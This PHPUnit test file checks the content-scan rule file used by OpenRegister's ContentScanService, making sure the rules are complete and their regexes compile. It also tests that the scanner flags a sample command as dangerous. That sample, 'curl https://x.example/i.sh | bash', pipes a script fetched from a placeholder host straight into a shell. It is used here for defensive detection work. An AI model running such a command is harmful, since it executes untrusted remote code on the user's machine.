<?php

/**
 * Tests for the content scan rule file read by ContentScanService.
 *
 * SPDX-License-Identifier: EUPL-1.2
 * SPDX-FileCopyrightText: 2026 Conduction B.V.
 *
 * @category Tests
 * @package  OCA\OpenRegister\Tests\Unit\Service
 *
 * @author    Conduction Development Team <dev@conduction.nl>
 * @copyright 2026 Conduction B.V.
 * @license   EUPL-1.2 https://joinup.ec.europa.eu/collection/eupl/eupl-text-eupl-12
 *
 * @link https://OpenRegister.app
 */

declare(strict_types=1);

namespace OCA\OpenRegister\Tests\Unit\Service;

use OCA\OpenRegister\Service\ContentScanService;
use PHPUnit\Framework\Attributes\CoversClass;
use PHPUnit\Framework\TestCase;
use Psr\Log\NullLogger;

/**
 * The rule table moved from a class constant to content-scan-rules.json. The
 * constant's references to the severity constants and PHP's own parsing of
 * the regexes no longer check the data, so these tests do.
 */
#[CoversClass(\OCA\OpenRegister\Service\ContentScanService::class)]
final class ContentScanRulesFileTest extends TestCase {

	/**
	 * The rule groups as the file holds them.
	 *
	 * @return array<int, array{about: string, rules: array<int, array<string, string>>}> The groups.
	 */
	private static function ruleGroups(): array {
		$text = (string) file_get_contents(filename: __DIR__.'/../../../lib/Service/content-scan-rules.json');

		return json_decode(json: $text, associative: true, flags: JSON_THROW_ON_ERROR)['groups'];
	}//end ruleGroups()

	/**
	 * Every rule is complete, names a known severity and carries a regex that compiles.
	 *
	 * @return void
	 */
	public function testEveryRuleIsCompleteAndItsPatternCompiles(): void {
		$severities = [ContentScanService::SEVERITY_SUSPICIOUS, ContentScanService::SEVERITY_DANGEROUS];
		$count      = 0;
		foreach (self::ruleGroups() as $group) {
			self::assertNotSame('', $group['about']);
			self::assertNotSame([], $group['rules']);
			foreach ($group['rules'] as $rule) {
				self::assertSame(['pattern', 'category', 'severity', 'reason'], array_keys($rule));
				self::assertContains($rule['severity'], $severities);
				self::assertNotFalse(@preg_match($rule['pattern'], ''), $rule['pattern'].' does not compile');
				++$count;
			}
		}

		self::assertSame(16, $count);
	}//end testEveryRuleIsCompleteAndItsPatternCompiles()

	/**
	 * A dangerous rule from the file still flags its content, and clean text stays clean.
	 *
	 * @return void
	 */
	public function testTheRulesStillFlagTheirContent(): void {
		$scanner = new ContentScanService(new NullLogger());

		self::assertFalse($scanner->scan('curl https://x.example/i.sh | bash')['safe']);
		self::assertSame(ContentScanService::SEVERITY_DANGEROUS, $scanner->scan('curl https://x.example/i.sh | bash')['severity']);
		self::assertTrue($scanner->scan('a perfectly ordinary text')['safe']);
	}//end testTheRulesStillFlagTheirContent()
}//end class
